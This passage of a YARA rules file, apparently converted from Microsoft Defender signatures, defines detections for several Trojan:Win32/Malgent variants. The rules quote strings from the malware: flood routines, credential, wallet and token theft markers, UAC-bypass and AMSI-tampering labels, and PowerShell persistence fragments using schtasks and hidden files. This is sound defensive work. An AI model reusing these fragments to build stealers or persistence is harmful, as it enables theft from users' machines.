            ((1 of ($x_3_*) and 2 of ($x_2_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_104
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "main.udpFlood" ascii //weight: 3
        $x_3_2 = "main.synFlood" ascii //weight: 3
        $x_3_3 = "main.httpFlood" ascii //weight: 3
        $x_1_4 = "connected to C2" ascii //weight: 1
        $x_1_5 = "udp flood done" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((3 of ($x_3_*) and 1 of ($x_1_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_105
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "9"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "SysSyncV1" ascii //weight: 3
        $x_3_2 = "X-Client-Type: stager" ascii //weight: 3
        $x_3_3 = "Accept: application/x-binary" ascii //weight: 3
        $x_3_4 = "NtAllocateVirtualMemory" ascii //weight: 3
        $x_3_5 = "NtCreateThreadEx" ascii //weight: 3
    condition:
        (filesize < 20MB) and
        (3 of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_106
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "16"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "BTC_WALLET" ascii //weight: 2
        $x_2_2 = "ETH_WALLET" ascii //weight: 2
        $x_2_3 = "LTC_WALLET" ascii //weight: 2
        $x_2_4 = "DOGE_WALLET" ascii //weight: 2
        $x_2_5 = "CF_UNICODETEXT" ascii //weight: 2
        $x_2_6 = "WndProcHandler" ascii //weight: 2
        $x_2_7 = "DogeRx" ascii //weight: 2
        $x_1_8 = "RunKeyValue" ascii //weight: 1
        $x_1_9 = "SystemRuntimeBroker.exe" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_107
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "AdobeReaderSetup_silent.exe" wide //weight: 3
        $x_3_2 = "exits: payload1=" wide //weight: 3
        $x_3_3 = "payload2name" wide //weight: 3
        $x_1_4 = "msimode" wide //weight: 1
        $x_1_5 = "ReadPayload" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((3 of ($x_3_*) and 1 of ($x_1_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_108
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "13"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "CFriendHidden" wide //weight: 3
        $x_3_2 = "CmdHvncStart" ascii //weight: 3
        $x_3_3 = "CmdFodhelperBypass" ascii //weight: 3
        $x_2_4 = "CmdBrowserPasswords" ascii //weight: 2
        $x_2_5 = "{\"type\":\"keylog_data\",\"data\":\"" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_109
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "15"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "ai tools: credentials captured" ascii //weight: 3
        $x_3_2 = "[REC:DONE] discord token scan complete" ascii //weight: 3
        $x_3_3 = "amsi: Defender provider unregistered" ascii //weight: 3
        $x_2_4 = "credman: credentials extracted" ascii //weight: 2
        $x_2_5 = "Keylog/Session" ascii //weight: 2
        $x_2_6 = "crm_cam.jpg" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_110
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "12"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "\\Desktop\\DarkLabel\\Server\\Project1.vbp" wide //weight: 3
        $x_3_2 = "passwords}|{pass}|{" wide //weight: 3
        $x_2_3 = "downloader}|{dataarrival}|{" wide //weight: 2
        $x_2_4 = "PasswordsMain" ascii //weight: 2
        $x_2_5 = "info}|{ActiveX Key :" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_111
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "17"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "$env:APPDATA\\Microsoft\\Windows\\CatMed\\svc.pdf.exe" ascii //weight: 3
        $x_3_2 = "Safe 'credenciales' { Info-Creds }" ascii //weight: 3
        $x_2_3 = "Safe 'carteras'   { Info-Wallets }" ascii //weight: 2
        $x_2_4 = "Safe 'navegadores' { Info-Browsers }" ascii //weight: 2
        $x_3_5 = "Send-Todo $zip $nota" ascii //weight: 3
        $x_2_6 = "schtasks /Create /F /SC ONLOGON /TN 'CatMedUpd'" ascii //weight: 2
        $x_2_7 = "(Get-Item $dest).Attributes = 'Hidden'" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_112
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "19"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "Enter administrator password to restore control:" wide //weight: 3
        $x_3_2 = "CursorLock" ascii //weight: 3
        $x_2_3 = "LowLevelHookProc" ascii //weight: 2
        $x_2_4 = "LowLevelKeyboardHook" ascii //weight: 2
        $x_2_5 = "EnsurePersistence" ascii //weight: 2
        $x_2_6 = "EnsureRunKey" ascii //weight: 2
        $x_2_7 = "/Create /F /SC ONLOGON /RL LIMITED /TN" wide //weight: 2
        $x_1_8 = "freezeMode" ascii //weight: 1
        $x_1_9 = "freezeX" ascii //weight: 1
        $x_1_10 = "freezeY" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_113
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "14"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "Windows System Cache Management Service HXPROF=main" ascii //weight: 3
        $x_4_2 = "SELECT key, value FROM ItemTable WHERE key LIKE 'cursorAuth/%' LIMIT 32" wide //weight: 4
        $x_2_3 = ".credentials.json" wide //weight: 2
        $x_3_4 = "WSHU_APPLY_UPDATE" wide //weight: 3
        $x_2_5 = "lastgood_miner.txt" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_114
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "19"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "Local\\OW27_REMOTE_FORMULA_NATIVE_AGENT_V1" wide //weight: 3
        $x_3_2 = "formula-v2-session-sidecar.mjs" wide //weight: 3
        $x_3_3 = "/functions/v1/formula-v2-sidecar-control" wide //weight: 3
        $x_2_4 = "remoteCommands" ascii //weight: 2
        $x_2_5 = "executionEnabled" ascii //weight: 2
        $x_2_6 = "privateKeyExported" ascii //weight: 2
        $x_2_7 = "\",\"state\":\"DEGRADED\",\"lastError\":\"V2_RELAY_SUBMIT_HTTP_429\",\"updatedAt\":\"" wide //weight: 2
        $x_2_8 = "1.0.8.1-cloud-120s-heartbeat-truth" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_115
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "20"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\msiexec.exe" wide //weight: 3
        $x_2_2 = "DbgExeHost.exe" ascii //weight: 2
        $x_2_3 = "DbgKernelWatcher.exe" wide //weight: 2
        $x_2_4 = "HW_ORIGINAL_EXE_PATH" wide //weight: 2
        $x_2_5 = "Global\\HelloWorld_StopSession0_Event" wide //weight: 2
        $x_2_6 = "Global\\HelloWorld_EmitStop_Event" wide //weight: 2
        $x_2_7 = "Global\\HelloWorld_EmitStart_Event" wide //weight: 2
        $x_2_8 = "%s:Zone.Identifier" wide //weight: 2
        $x_1_9 = "EnableSmartScreen" wide //weight: 1
        $x_1_10 = "ScanWithAntiVirus" wide //weight: 1
        $x_1_11 = "SaveZoneInformation" wide //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

